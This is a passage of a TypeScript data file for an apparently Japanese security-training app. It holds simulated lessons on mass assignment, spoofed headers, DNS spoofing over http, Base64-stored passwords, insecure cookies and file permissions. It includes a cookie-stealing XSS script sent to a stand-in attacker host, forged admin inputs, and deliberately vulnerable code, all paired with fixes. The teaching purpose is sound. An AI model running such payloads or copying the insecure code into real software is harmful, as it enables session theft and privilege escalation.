import type { ScaffoldingPilot } from "@/data/scaffoldingPilotData";

/**
 * 足場 UI の横展開 第 3 弾（1/2）：導入・基礎（s00 / f01〜f05）と、卒業総合演習（s30）。
 * すべて擬似デモで、実際の通信・実行は一切行わない。値はダミー（IP は文書用の予約アドレス）。
 */
export const EXT_PILOTS_5: Record<string, ScaffoldingPilot> = {
  /* ============================== 第0章：Web と通信の超入門（s00） ============================== */
  s00: {
    id: "s00",
    hook: {
      id: "s00-hook",
      title: "「非表示」にした項目を書き換えただけで、一般会員が管理者になった",
      intro:
        "会員登録フォームには、画面に見えない隠し項目（hidden）で role=user が入っています。ブラウザの開発者ツールで、この値を書き換えて送るとどうなるでしょうか？ 擬似デモで確かめます（実際の送信はしません）。",
      inputLabel: "送信する role の値（編集できます）",
      initial: "user",
      chips: [
        { label: "正規：画面のまま（user）", value: "user" },
        { label: "攻撃：隠し項目を admin に書き換え", value: "admin" },
      ],
      request: (v) => `POST /api/signup HTTP/1.1\nContent-Type: application/x-www-form-urlencoded\n\nemail=taro@example.test&password=********&role=${v}`,
      simulate: (v) => {
        if (/admin/i.test(v)) {
          return {
            breached: true,
            log: [
              "HTTP/1.1 201 Created",
              '{ "id": 5021, "email": "taro@example.test", "role": "admin" }',
              "⚠ 画面に出していなかっただけの項目を、サーバーがそのまま信じました。この会員は、全ユーザーの管理画面に入れます。",
            ],
          };
        }
        return { breached: false, log: ["HTTP/1.1 201 Created", '{ "id": 5021, "email": "taro@example.test", "role": "user" }', "（一般会員として登録されました）"] };
      },
      think: {
        question: "管理者になれてしまった、直接の原因は？",
        options: [
          "画面に見えない項目でも、利用者が自由に書き換えて送れるのに、サーバーがその値をそのまま採用した",
          "パスワードが短かった",
          "登録フォームのデザインが古かった",
        ],
        answer: 0,
        explain: "ブラウザに渡したものは、すべて利用者の手元にあります。「見えない」は「守られている」ではありません。権限の値は、サーバーが決めます（CWE-602 / CWE-915）。",
      },
      essence: [
        "ブラウザから届く値（フォーム・Cookie・ヘッダ・URL）は、すべて「自己申告」です。開発者ツールや curl で、誰でも書き換えられます。",
        "大事な値（権限・金額・持ち主）は、サーバーが決めます。クライアントから受け取るのは、メールアドレスやパスワードのように、本人が決めてよい値だけです。",
        "「どの項目を受け取るか」を許可リストで決めておくと、知らない項目が混ざっても、無視されます。",
      ],
      fix: {
        beforeLabel: "Before（送られた値をそのまま保存）",
        before: "const user = await db.user.create({ data: req.body });",
        afterLabel: "After（受け取る項目を限定し、権限はサーバーが決める）",
        after: "const { email, password } = req.body;\nconst user = await db.user.create({\n  data: { email, passwordHash: await hash(password), role: \"user\" },\n});",
        note: "role=admin を付けて登録しても、一般会員になることを確かめます。",
      },
    },
    lens: {
      title: "「信用してよい値」を、3 つの深さで",
      simple: {
        paragraphs: [
          "たとえ：レストランの注文票に、お客さんが自分で「会計は 0 円」と書き足して、店員がそのまま通してしまう状態です。",
          "1 行で：お客さんが書ける欄と、お店だけが書く欄を、分ける。",
        ],
      },
      tech: {
        paragraphs: [
          "HTTP リクエストは、すべて、クライアントが組み立てた文字列です。hidden 項目・Cookie・独自ヘッダ・JavaScript の検証も、攻撃者は、画面を通さずに直接送れます。",
          "サーバー側で、(1) 受け取る項目を許可リストで限定し、(2) 型・長さ・範囲を検証し、(3) 権限や金額など、重要な値は、サーバーが決めて保存します。",
        ],
      },
      ops: {
        paragraphs: [
          "レビューでは、「リクエストの body を、そのままデータベースへ渡していないか」を、最初に探します。AI が生成したコードで、とくに多い失敗です。",
          "AI アシスタント向けの規約には、次のように書いておきます。",
        ],
        code: {
          label: ".cursor/rules / CLAUDE.md に書く規約の例",
          code: "- リクエストの body をそのまま DB に渡さない。受け取る項目を許可リストで指定する。\n- role・price・ownerId など、サーバーが決める値は、クライアントから受け取らない。\n- 入力は、サーバー側で、型・長さ・範囲を検証する（画面の検証は補助）。",
        },
      },
    },
    stickies: {
      filename: "app/api/signup/route.ts",
      code: `export async function POST(req: Request) {
  const body = await req.json();

  // フォームの項目をそのまま保存する（便利なので）
  const user = await db.user.create({
    data: body,
  });

  return Response.json(user, { status: 201 });
}`,
      stickies: [
        { line: 1, color: "blue", title: "このファイルの役割", body: "会員登録の API です。誰でも、ログインなしで呼べるので、入力は、すべて信用できない前提で扱います。" },
        { line: 6, color: "yellow", title: "data: body", body: "送られたすべての項目を、そのまま保存しています。role や isAdmin を混ぜると、権限が書き換わります。" },
        { line: 9, color: "yellow", title: "保存した内容を、そのまま返す", body: "パスワードのハッシュなど、内部の項目まで、レスポンスに含まれる恐れがあります。返す項目も限定します。" },
        { line: 4, color: "green", title: "実務メモ：コメントの「便利」に注意", body: "「便利だから」で入った近道は、事故の入口です。レビューでは、許可リストに替えるよう指摘します。" },
      ],
    },
    bridge: {
      title: "「送られた値を信じる」バグを、コードレビューで見抜こう",
      note: "最初の 1 問として、Mass Assignment（一括代入）の PR を読んでみましょう。",
      actions: [
        { label: "🔍 PR コード監査 #050（プロフィール更新）に挑戦", action: { kind: "audit", id: "050" } },
        { label: "⚔️ Mini Burp：Mass Assignment シナリオで試す", action: { kind: "lab", tab: "burp", index: 5 } },
        { label: "🧪 Patch Sandbox：許可リストで受け取る問題", action: { kind: "lab", tab: "patch", index: 9 } },
      ],
    },
  },

  /* ============================== HTTP / HTTPS（f01） ============================== */
  f01: {
    id: "f01",
    hook: {
      id: "f01-hook",
      title: "ヘッダを 1 行足しただけで、管理者用 API が 200 で答えた",
      intro:
        "社内向けの管理 API は、「X-Role ヘッダが admin のときだけ許可」という確認をしています。このヘッダを、自分で書いて送るとどうなるでしょうか？ 擬似デモで確かめます（実際の通信はしません）。",
      inputLabel: "X-Role ヘッダの値（編集できます）",
      initial: "guest",
      chips: [
        { label: "正規：何も付けない（guest）", value: "guest" },
        { label: "攻撃：自分で admin と名乗る", value: "admin" },
      ],
      request: (v) => `GET /api/admin/users HTTP/1.1\nHost: api.acme.example\nX-Role: ${v}\n\n（ログインしていない状態）`,
      simulate: (v) => {
        if (/admin/i.test(v)) {
          return {
            breached: true,
            log: [
              "HTTP/1.1 200 OK",
              '[{ "id": 1, "email": "ceo@acme.example" }, { "id": 2, "email": "cfo@acme.example" }, …]',
              "⚠ ヘッダは、誰でも自由に書けます。サーバーが、その自己申告を信じたので、ログインなしで一覧が返りました。",
            ],
          };
        }
        return { breached: false, log: ["HTTP/1.1 401 Unauthorized", '{ "error": "login required" }', "（ログインが必要、という返事です）"] };
      },
      think: {
        question: "ログインなしで 200 が返った、直接の原因は？",
        options: [
          "クライアントが自由に書けるヘッダを、権限の根拠にしたから",
          "HTTPS を使っていなかったから",
          "API の URL が長かったから",
        ],
        answer: 0,
        explain: "リクエストのヘッダ・Cookie・URL は、すべて、送る側が書けます。権限の根拠にできるのは、サーバーが検証した、署名つきのセッションやトークンだけです。",
      },
      essence: [
        "HTTP は、「お願い（リクエスト）」と「返事（レスポンス）」の、文字のやり取りです。リクエストは、誰でも自由に組み立てられます。",
        "ステータスコードは、返事の結果です。401 は「あなたが誰か分からない」、403 は「誰かは分かるが、許可しない」を表します。",
        "HTTPS は、この会話を、鍵つきの封筒に入れて運ぶだけです。封筒の中の書き方は、HTTP と同じなので、中身の確認は、別に必要です。",
      ],
      fix: {
        beforeLabel: "Before（自己申告のヘッダを信じる）",
        before: "if (req.headers.get(\"x-role\") === \"admin\") return Response.json(users);",
        afterLabel: "After（サーバーが検証したセッションで判断）",
        after: "const session = await getSession(req); // 署名・有効期限を検証\nif (!session) return new Response(null, { status: 401 });\nif (session.role !== \"admin\") return new Response(null, { status: 403 });\nreturn Response.json(users);",
        note: "X-Role: admin を付けても、401 / 403 になることを確かめます。",
      },
    },
    lens: {
      title: "HTTP の会話を、3 つの深さで",
      simple: {
        paragraphs: [
          "たとえ：HTTP は、「注文票」と「レシート」のやり取りです。注文票は、お客さんが自由に書けますが、レシートの内容は、お店が決めます。",
          "1 行で：リクエストは自己申告。信じる前に、サーバーが確かめる。",
        ],
      },
      tech: {
        paragraphs: [
          "リクエストは、Method・Path・ヘッダ・body で構成されます。レスポンスは、ステータスコード・ヘッダ・body です。どれも、プロキシや開発者ツールで、書き換えられます。",
          "認証（誰か）は 401、認可（してよいか）は 403 で区別します。HTTPS（TLS）は、盗聴と改ざんを防ぐ層で、アプリの権限確認の代わりにはなりません。",
        ],
      },
      ops: {
        paragraphs: [
          "ログには、ステータスコードの傾向（401 / 403 の急増）が、攻撃の初期サインとして出ます。ヘッダは、リバースプロキシ（内部）が付けたものだけを信用し、外から来た同名のヘッダは、入口で消します。",
          "AI アシスタント向けの規約には、次のように書いておきます。",
        ],
        code: {
          label: ".cursor/rules / CLAUDE.md に書く規約の例",
          code: "- 権限の判断に、X-Role などクライアントが書けるヘッダを使わない。\n- 未ログインは 401、権限なしは 403 を返す（200 でエラーを返さない）。\n- 内部用ヘッダは、入口（リバースプロキシ）で外部からの値を削除してから付与する。",
        },
      },
    },
    stickies: {
      filename: "app/api/admin/users/route.ts",
      code: `export async function GET(req: Request) {
  // ゲートウェイから来るヘッダで、管理者かを判断する
  const role = req.headers.get("x-role");

  if (role === "admin") {
    const users = await db.user.findMany();
    return Response.json(users);
  }

  return Response.json({ users: [] }, { status: 200 });
}`,
      stickies: [
        { line: 1, color: "blue", title: "このファイルの役割", body: "ユーザー一覧を返す管理 API です。メールアドレスなどの個人情報を含むので、権限の確認が必須です。" },
        { line: 3, color: "yellow", title: "x-role ヘッダ", body: "クライアントが自由に書けるヘッダです。ゲートウェイが付ける前提でも、直接このサーバーに届く経路があれば、偽装されます。" },
        { line: 10, color: "yellow", title: "拒否なのに 200", body: "権限がないのに 200 を返すと、監視でも、攻撃の試行が見えません。401 / 403 を返します。" },
        { line: 2, color: "green", title: "実務メモ：コメントの前提を疑う", body: "「ゲートウェイから来る」という前提は、コードに残りません。署名つきセッションの検証に替えます。" },
      ],
    },
    bridge: {
      title: "「ヘッダを信じる」バグを、実際に探してみよう",
      note: "認可の確認が足りない PR は、ヘッダや URL の値を、そのまま信じています。",
      actions: [
        { label: "🔍 PR コード監査 #081（内部ユーザー一覧）に挑戦", action: { kind: "audit", id: "081" } },
        { label: "⚔️ Mini Burp：JWT シナリオで、トークンを書き換える", action: { kind: "lab", tab: "burp", index: 1 } },
        { label: "🔍 PR コード監査 #082（エラーメッセージ）に挑戦", action: { kind: "audit", id: "082" } },
      ],
    },
  },

  /* ============================== ネットワークと DNS（f02） ============================== */
  f02: {
    id: "f02",
    hook: {
      id: "f02-hook",
      title: "カフェの Wi-Fi で、本物そっくりのログイン画面にパスワードを渡していた",
      intro:
        "カフェの偽 Wi-Fi が、DNS の返事を書き換え、bank.example.test を攻撃者のサーバー（203.0.113.66）に向けました。接続先の URL が http:// か https:// かで、何が変わるでしょうか？ 擬似デモで確かめます。",
      inputLabel: "ブックマークの URL（編集できます）",
      initial: "https://bank.example.test/login",
      chips: [
        { label: "正規：https:// で接続", value: "https://bank.example.test/login" },
        { label: "攻撃：http:// のブックマーク", value: "http://bank.example.test/login" },
      ],
      request: (v) => `# DNS が書き換えられた環境\n$ nslookup bank.example.test\n  -> 203.0.113.66   （本物は 198.51.100.10）\n\nブラウザが開く URL: ${v}`,
      simulate: (v) => {
        if (/^http:\/\//i.test(v.trim())) {
          return {
            breached: true,
            log: [
              "接続先: 203.0.113.66（攻撃者のサーバー）",
              "画面: 本物そっくりのログインページが表示される",
              "POST /login  user=taro  password=********   -> 攻撃者のサーバーが受信",
              "⚠ http は、相手が本物かを確かめません。DNS が書き換わると、気づかないまま、パスワードを渡します。",
            ],
          };
        }
        return {
          breached: false,
          log: ["接続先: 203.0.113.66", "TLS 証明書の確認: 失敗（bank.example.test の証明書ではありません）", "ブラウザ: 「この接続ではプライバシーが保護されません」を表示し、接続を中止", "（偽サーバーには、パスワードが届きませんでした）"],
        };
      },
      think: {
        question: "パスワードが攻撃者に渡った、直接の原因は？",
        options: [
          "http で接続し、接続先が本物かを、証明書で確かめなかった",
          "パスワードが短かった",
          "DNS の名前が長かった",
        ],
        answer: 0,
        explain: "DNS は、名前を IP アドレスに変える仕組みで、書き換えられることがあります。HTTPS は、「接続先が本物か」を証明書で確かめるので、書き換えを検知できます。",
      },
      essence: [
        "DNS は、「bank.example.test」のような名前を、IP アドレスに変える「電話帳」です。電話帳が書き換えられると、本物の名前でも、別の場所につながります。",
        "HTTPS（TLS）は、証明書で、「つながった先が、本物の名前の持ち主か」を確かめます。http は、確かめません。",
        "サイト側は、HSTS で「このサイトは、常に https で」と、ブラウザに覚えさせます。",
      ],
      fix: {
        beforeLabel: "Before（http でも受け付ける）",
        before: "server { listen 80; server_name bank.example.test; location / { proxy_pass http://app; } }",
        afterLabel: "After（https へ強制＋HSTS）",
        after: "server { listen 80; return 301 https://$host$request_uri; }\nserver {\n  listen 443 ssl;\n  add_header Strict-Transport-Security \"max-age=63072000; includeSubDomains; preload\" always;\n}",
        note: "http で開いても、https に切り替わり、証明書エラーが出る接続は、中止されることを確かめます。",
      },
    },
    lens: {
      title: "ネットワークと DNS を、3 つの深さで",
      simple: {
        paragraphs: [
          "たとえ：DNS は、電話帳です。電話帳の番号が、すり替えられると、「銀行」に電話したつもりが、詐欺師につながります。",
          "1 行で：つながった先が、本物かを、証明書で確かめる（HTTPS）。",
        ],
      },
      tech: {
        paragraphs: [
          "名前解決は、通常、暗号化されず、検証もされません。偽の Wi-Fi・汚染されたキャッシュ・hosts の書き換えで、別の IP に向けられます。",
          "TLS は、(1) 暗号化、(2) 改ざん検知、(3) サーバー証明書による相手の確認、を提供します。証明書の検証を無効にすると、(3) が失われます。",
        ],
      },
      ops: {
        paragraphs: [
          "本番では、HSTS（プリロード）・証明書の自動更新・CAA レコード・DNSSEC を整えます。開発用に切った「証明書検証の無効化」が、本番に残っていないかを、レビューで確認します。",
          "AI アシスタント向けの規約には、次のように書いておきます。",
        ],
        code: {
          label: ".cursor/rules / CLAUDE.md に書く規約の例",
          code: "- 外部への通信は https のみ。http:// の URL を直書きしない。\n- rejectUnauthorized: false / verify=False など、証明書検証の無効化を入れない。\n- 本番のレスポンスには Strict-Transport-Security を付ける。",
        },
      },
    },
    stickies: {
      filename: "lib/http-client.ts",
      code: `import https from "node:https";

// 社内の検証環境でエラーになるので、証明書の確認をやめる
const agent = new https.Agent({
  rejectUnauthorized: false,
});

export async function callPartner(path: string) {
  const res = await fetch("http://partner.example.test" + path, {
    // @ts-expect-error node 専用の指定
    agent,
  });
  return res.json();
}`,
      stickies: [
        { line: 1, color: "blue", title: "このファイルの役割", body: "取引先の API を呼ぶ共通クライアントです。ここでの設定が、すべての通信に効きます。" },
        { line: 5, color: "yellow", title: "rejectUnauthorized: false", body: "証明書の検証をやめる指定です。偽のサーバーにつながっても、気づけません。" },
        { line: 9, color: "yellow", title: "http:// の直書き", body: "暗号化されない通信です。トークンや個人情報が、途中で読まれたり、書き換えられたりします。" },
        { line: 3, color: "green", title: "実務メモ：「検証環境でだけ」は残る", body: "一時的な回避は、本番に混ざります。環境変数で分け、本番では、無効化できない作りにします。" },
      ],
    },
    bridge: {
      title: "ネットワークの設定ミスを、コードレビューで見抜こう",
      note: "サーバーから外へ通信するコードは、接続先の確認が甘いと、踏み台にされます。",
      actions: [
        { label: "🔍 PR コード監査 #113（リンクプレビュー）に挑戦", action: { kind: "audit", id: "113" } },
        { label: "⚔️ Mini Burp：SSRF シナリオで、内部へ向ける", action: { kind: "lab", tab: "burp", index: 7 } },
        { label: "🧪 Patch Sandbox：SSRF の URL 検証を直す", action: { kind: "lab", tab: "patch", index: 8 } },
      ],
    },
  },

  /* ============================== 暗号化・ハッシュ・エンコード（f03） ============================== */
  f03: {
    id: "f03",
    hook: {
      id: "f03-hook",
      title: "「暗号化して保存」したはずのパスワードが、データベースを見た人に丸読みされた",
      intro:
        "あるサービスは、パスワードを「Base64 で暗号化して」保存していました。データベースのダンプが流出したとき、保存された文字列から、何が分かるでしょうか？ 擬似デモで確かめます（ダミーのデータです）。",
      inputLabel: "データベースに保存されていた値（編集できます）",
      initial: "$argon2id$v=19$m=65536,t=3,p=4$c2FsdHNhbHQ$K9mQ2xWb1m0...（省略）",
      chips: [
        { label: "正規：argon2id のハッシュ", value: "$argon2id$v=19$m=65536,t=3,p=4$c2FsdHNhbHQ$K9mQ2xWb1m0...（省略）" },
        { label: "攻撃：Base64 で保存された値", value: "UGFzc3dvcmQtMTIzIQ==" },
      ],
      request: (v) => `-- 流出したダンプの 1 行\nINSERT INTO users (email, secret) VALUES ('taro@example.test', '${v}');\n\n$ echo '${v.slice(0, 40)}' | base64 -d`,
      simulate: (v) => {
        const t = v.trim();
        if (/^[A-Za-z0-9+/]{8,}={0,2}$/.test(t)) {
          let decoded = "";
          try {
            decoded = atob(t);
          } catch {
            decoded = "";
          }
          if (/^[\x20-\x7e]+$/.test(decoded)) {
            return {
              breached: true,
              log: [`$ base64 -d  ->  ${decoded}`, "⚠ Base64 は「暗号化」ではなく、誰でも元に戻せる「文字の書き換え（エンコード）」です。パスワードが、そのまま読めました。"],
            };
          }
        }
        return { breached: false, log: ["$ base64 -d  ->  （意味のあるデータになりません）", "（ソルト付きの、遅いハッシュです。元のパスワードには、戻せません）"] };
      },
      think: {
        question: "パスワードが読めてしまった、直接の原因は？",
        options: [
          "鍵のいらない「エンコード」を、「暗号化」だと思って使ったから",
          "保存した文字列が、長すぎたから",
          "データベースの種類が古かったから",
        ],
        answer: 0,
        explain: "エンコード（Base64 など）は、形式を変えるだけで、秘密を守りません。パスワードには、元に戻せない、遅いハッシュ（argon2id / bcrypt）を使います。",
      },
      essence: [
        "エンコード（Base64・URL エンコード）は、「見た目の変換」です。鍵がなく、誰でも戻せます。",
        "暗号化は、鍵を持つ人だけが戻せる変換です。ハッシュは、元に戻せない変換で、パスワードの保存や、改ざんの検知に使います。",
        "パスワードは、ソルト（ユーザーごとのランダム値）を付け、わざと遅くしたハッシュ（argon2id・bcrypt）で保存します。",
      ],
      fix: {
        beforeLabel: "Before（Base64 で保存）",
        before: "const stored = Buffer.from(password).toString(\"base64\");",
        afterLabel: "After（argon2id でハッシュ化）",
        after: "import argon2 from \"argon2\";\nconst stored = await argon2.hash(password, { type: argon2.argon2id });\n// 検証は await argon2.verify(stored, input)",
        note: "保存値から、元のパスワードに戻せないこと、同じパスワードでも、保存値が毎回違うことを確かめます。",
      },
    },
    lens: {
      title: "エンコード・暗号化・ハッシュを、3 つの深さで",
      simple: {
        paragraphs: [
          "たとえ：エンコードは「文字を縦書きにしただけ」、暗号化は「鍵つきの金庫」、ハッシュは「ミキサーにかけたスムージー（元に戻せない）」です。",
          "1 行で：目的で選ぶ。読みやすく変えるなら、エンコード。隠すなら暗号化。確かめるだけなら、ハッシュ。",
        ],
      },
      tech: {
        paragraphs: [
          "Base64 は、バイナリを文字にする変換で、秘匿性はありません。共通鍵暗号（AES-GCM）は、鍵と、毎回違う IV（ノンス）が要ります。公開鍵暗号や署名は、鍵の受け渡しと本人確認に使います。",
          "パスワードの保存は、argon2id・bcrypt・scrypt のような、計算コストを調整できる専用のハッシュを使います。SHA-256 の単純な 1 回では、速すぎて、総当たりに弱くなります。",
        ],
      },
      ops: {
        paragraphs: [
          "暗号の「自作」は避け、実績のあるライブラリの既定値を使います。鍵は、コードに書かず、シークレット管理から渡します。",
          "AI アシスタント向けの規約には、次のように書いておきます。",
        ],
        code: {
          label: ".cursor/rules / CLAUDE.md に書く規約の例",
          code: "- パスワードは argon2id（または bcrypt）で保存する。Base64・MD5・SHA-1・単純な SHA-256 は使わない。\n- 暗号化には AES-256-GCM を使い、IV は毎回ランダムに生成する（固定しない）。\n- 鍵やシークレットは、コード・.env のコミットに入れない。",
        },
      },
    },
    stickies: {
      filename: "lib/password.ts",
      code: `import crypto from "node:crypto";

// パスワードは暗号化して保存する（セキュリティ対策）
export function protect(password: string): string {
  return Buffer.from(password).toString("base64");
}

export function check(password: string, stored: string): boolean {
  return protect(password) === stored;
}

export function weakHash(value: string): string {
  return crypto.createHash("md5").update(value).digest("hex");
}`,
      stickies: [
        { line: 1, color: "blue", title: "このファイルの役割", body: "パスワードの保存と照合をまとめた関数です。流出したとき、被害が決まる場所です。" },
        { line: 5, color: "yellow", title: "Base64 は暗号化ではない", body: "誰でも元に戻せます。関数名が protect でも、守っていません。argon2id に替えます。" },
        { line: 9, color: "yellow", title: "=== による比較", body: "保存値との比較は、タイミング攻撃の対象になります。ハッシュライブラリの verify を使います。" },
        { line: 13, color: "green", title: "実務メモ：MD5 の見分け方", body: "md5・sha1 の文字を見たら、用途を確認します。パスワードや署名には、使いません。" },
      ],
    },
    bridge: {
      title: "保存のしかたの間違いを、コードレビューで見抜こう",
      note: "暗号まわりの PR は、関数名より、中身のアルゴリズムを読むのがコツです。",
      actions: [
        { label: "🔍 PR コード監査 #112（argon2id）に挑戦", action: { kind: "audit", id: "112" } },
        { label: "🔍 PR コード監査 #070（メールとパスワード登録）に挑戦", action: { kind: "audit", id: "070" } },
        { label: "🔍 PR コード監査 #097（固定 IV の暗号化）に挑戦", action: { kind: "audit", id: "097" } },
      ],
    },
  },

  /* ============================== Cookie・セッション・トークン（f04） ============================== */
  f04: {
    id: "f04",
    hook: {
      id: "f04-hook",
      title: "コメント欄の 1 行のスクリプトで、ログイン中の Cookie が盗まれた",
      intro:
        "掲示板のコメントに、悪意あるスクリプトが入りました。ログイン用の Cookie に、HttpOnly が付いているかどうかで、結果はどう変わるでしょうか？ 擬似デモで確かめます（実際のスクリプトは実行しません）。",
      inputLabel: "サーバーが返す Set-Cookie（編集できます）",
      initial: "Set-Cookie: sid=9f8e7d6c; Path=/; Secure; HttpOnly; SameSite=Lax",
      chips: [
        { label: "正規：Secure / HttpOnly / SameSite 付き", value: "Set-Cookie: sid=9f8e7d6c; Path=/; Secure; HttpOnly; SameSite=Lax" },
        { label: "攻撃：属性なし（既定のまま）", value: "Set-Cookie: sid=9f8e7d6c; Path=/" },
      ],
      request: (v) => `${v}\n\n# コメントに混入したスクリプト\n<script>new Image().src = "https://evil.example.test/?c=" + document.cookie</script>`,
      simulate: (v) => {
        if (!/HttpOnly/i.test(v)) {
          return {
            breached: true,
            log: [
              "GET https://evil.example.test/?c=sid=9f8e7d6c   <- 被害者のブラウザから送信",
              "⚠ HttpOnly がないと、画面のスクリプトから Cookie を読めます。攻撃者は、同じ sid を使って、被害者になりすまして、ログインできます。",
            ],
          };
        }
        return { breached: false, log: ['document.cookie  ->  ""（sid は、スクリプトから読めません）', "（スクリプトが動いても、セッション ID は盗めませんでした）"] };
      },
      think: {
        question: "Cookie が盗まれた、直接の原因は？",
        options: [
          "HttpOnly がなく、画面のスクリプトから Cookie を読めたから",
          "Cookie の名前が sid だったから",
          "Path が / だったから",
        ],
        answer: 0,
        explain: "HttpOnly は、Cookie をスクリプトから見えなくします。XSS を完全に防ぐものではありませんが、セッション盗難の被害を、大きく減らします。",
      },
      essence: [
        "HTTP は、毎回「初対面」の会話です。ログイン状態は、サーバーが渡した「入場リストバンド（セッション ID）」を、毎回見せることで保ちます。",
        "リストバンドを盗まれると、なりすまされます。Secure（https のみ）・HttpOnly（スクリプトから読めない）・SameSite（他サイトからの送信を制限）の 3 点を付けます。",
        "ログイン成功時に、セッション ID を発行し直し、ログアウト時には、サーバー側で無効にします。",
      ],
      fix: {
        beforeLabel: "Before（属性なし）",
        before: "res.setHeader(\"Set-Cookie\", `sid=${id}; Path=/`);",
        afterLabel: "After（3 点セット＋期限）",
        after: "res.setHeader(\"Set-Cookie\", `sid=${id}; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3600`);",
        note: "開発者ツールの Application タブで、Cookie の HttpOnly・Secure 欄が、チェックされていることを確かめます。",
      },
    },
    lens: {
      title: "Cookie とセッションを、3 つの深さで",
      simple: {
        paragraphs: [
          "たとえ：セッション ID は、遊園地の入場リストバンドです。盗まれると、他人が、あなたとして乗り物に乗れます。",
          "1 行で：リストバンドは、スクリプトから見えず、https でだけ運ぶ。",
        ],
      },
      tech: {
        paragraphs: [
          "Cookie は、ブラウザが、条件に合うリクエストに、自動で付ける値です。自動で付くことが、CSRF の原因にもなるため、SameSite で、他サイトからの送信を制限します。",
          "セッション ID は、推測できない長さのランダム値にします。ログイン直後の再発行（セッション固定化の対策）と、サーバー側での失効が必要です。",
        ],
      },
      ops: {
        paragraphs: [
          "フレームワークの既定値に任せず、属性を明示します。本番で Secure が外れる設定（開発用の分岐）が残っていないかを、レビューで確認します。",
          "AI アシスタント向けの規約には、次のように書いておきます。",
        ],
        code: {
          label: ".cursor/rules / CLAUDE.md に書く規約の例",
          code: "- セッション Cookie には Secure・HttpOnly・SameSite=Lax 以上を必ず付ける。\n- ログイン成功時にセッション ID を再発行し、ログアウト時にサーバー側で破棄する。\n- トークンを localStorage に保存しない（XSS で読まれる）。",
        },
      },
    },
    stickies: {
      filename: "lib/session.ts",
      code: `export function startSession(res: Response, userId: string) {
  const id = Math.random().toString(36).slice(2);
  sessions.set(id, { userId });

  res.headers.append(
    "Set-Cookie",
    \`sid=\${id}; Path=/; Max-Age=31536000\`
  );
}`,
      stickies: [
        { line: 1, color: "blue", title: "このファイルの役割", body: "ログイン成功時に、セッションを開始する関数です。ここで作る ID と Cookie が、ログイン状態のすべてです。" },
        { line: 2, color: "yellow", title: "Math.random()", body: "予測できる乱数です。セッション ID は、crypto.randomUUID() など、暗号用の乱数で作ります。" },
        { line: 7, color: "yellow", title: "属性が何もない", body: "Secure・HttpOnly・SameSite がありません。盗難と CSRF の両方に弱くなります。" },
        { line: 7, color: "green", title: "実務メモ：有効期限は短く", body: "1 年（31536000 秒）は長すぎます。通常は、数時間〜数日にし、操作ごとに延長します。" },
      ],
    },
    bridge: {
      title: "Cookie まわりの設定ミスを、コードレビューで見抜こう",
      note: "ログインの PR は、Cookie の属性と、セッションの作り方を、必ず確認します。",
      actions: [
        { label: "🔍 PR コード監査 #061（メールとパスワードのログイン）に挑戦", action: { kind: "audit", id: "061" } },
        { label: "🔍 PR コード監査 #084（セッション固定化）に挑戦", action: { kind: "audit", id: "084" } },
        { label: "⚔️ Mini Burp：CSRF シナリオで、Cookie の自動送信を試す", action: { kind: "lab", tab: "burp", index: 4 } },
      ],
    },
  },

  /* ============================== Linux・権限・ログ（f05） ============================== */
  f05: {
    id: "f05",
    hook: {
      id: "f05-hook",
      title: "共有サーバーで、別のユーザーが .env を cat して、本番の鍵を持ち出した",
      intro:
        "アプリの設定ファイル .env には、データベースのパスワードが入っています。ファイルの権限（chmod）を、どう設定するかで、同じサーバーの別ユーザーが読めるかが決まります。擬似デモで確かめます。",
      inputLabel: "chmod のモード（編集できます）",
      initial: "600",
      chips: [
        { label: "正規：600（本人だけ）", value: "600" },
        { label: "攻撃：644（みんなが読める）", value: "644" },
      ],
      request: (v) => `$ chmod ${v} /srv/app/.env\n$ ls -l /srv/app/.env\n\n# 別のユーザー（intern）が実行\n$ cat /srv/app/.env`,
      simulate: (v) => {
        const m = v.trim().match(/^[0-7]{3,4}$/);
        const last = m ? Number(v.trim().slice(-1)) : 0;
        if (m && (last & 4) !== 0) {
          return {
            breached: true,
            log: [
              "DATABASE_URL=postgres://app:S3cr3t-Pass@db.internal/prod",
              "STRIPE_SECRET_KEY=sk_live_********（ダミー）",
              "⚠ 「その他のユーザー」に読み取り権限があるので、同じサーバーの誰でも、秘密を読めました。",
            ],
          };
        }
        return { breached: false, log: ["cat: /srv/app/.env: Permission denied", "（所有者以外は、読めません）"] };
      },
      think: {
        question: "別のユーザーが .env を読めた、直接の原因は？",
        options: [
          "「その他のユーザー」にも、読み取り権限を与えていたから",
          "ファイル名に、ドットが付いていたから",
          "Linux のバージョンが古かったから",
        ],
        answer: 0,
        explain: "chmod の 3 桁は、所有者・グループ・その他の順です。末尾が 4 以上なら、その他のユーザーも読めます。秘密のファイルは、600 か 640 にします。",
      },
      essence: [
        "Linux の権限は、「所有者・グループ・その他」の 3 つに、読む(r=4)・書く(w=2)・実行する(x=1) を足して決めます。",
        "アプリは、専用の一般ユーザーで動かし、root では動かしません。侵入されても、被害が、そのユーザーの範囲に収まります。",
        "ログは、事故のあとに、「誰が・いつ・何をしたか」を調べる唯一の手がかりです。パスワードやトークンは、ログに出しません。",
      ],
      fix: {
        beforeLabel: "Before（誰でも読める）",
        before: "chmod 644 /srv/app/.env\nchown root:root /srv/app/.env",
        afterLabel: "After（アプリの専用ユーザーだけ）",
        after: "chown app:app /srv/app/.env\nchmod 600 /srv/app/.env\n# systemd: User=app / NoNewPrivileges=true",
        note: "別ユーザーで cat して、Permission denied になること、アプリが正常に起動することを確かめます。",
      },
    },
    lens: {
      title: "Linux の権限とログを、3 つの深さで",
      simple: {
        paragraphs: [
          "たとえ：ファイルの権限は、マンションの鍵です。自分の部屋だけ開く鍵（600）か、全員の部屋が開く合鍵（777）かで、安全さが変わります。",
          "1 行で：必要な人にだけ、必要なぶんだけ、鍵を渡す。",
        ],
      },
      tech: {
        paragraphs: [
          "権限は、数字（chmod 640）か、記号（u=rw,g=r,o=）で指定します。ディレクトリでは、x が「中に入れる」の意味です。777 は、書き込みも実行も全員に許すので、通常は避けます。",
          "ログは、アクセスログ（誰が何を呼んだか）・認証ログ・アプリのログに分かれます。時刻は UTC で統一し、改ざんされにくい別の場所へ、転送します。",
        ],
      },
      ops: {
        paragraphs: [
          "権限は、コンテナの Dockerfile（USER）や systemd のユニットでも、同じ考え方で絞ります。レビューでは、chmod 777 や、root 実行の記述を、見つけたら、理由を確認します。",
          "AI アシスタント向けの規約には、次のように書いておきます。",
        ],
        code: {
          label: ".cursor/rules / CLAUDE.md に書く規約の例",
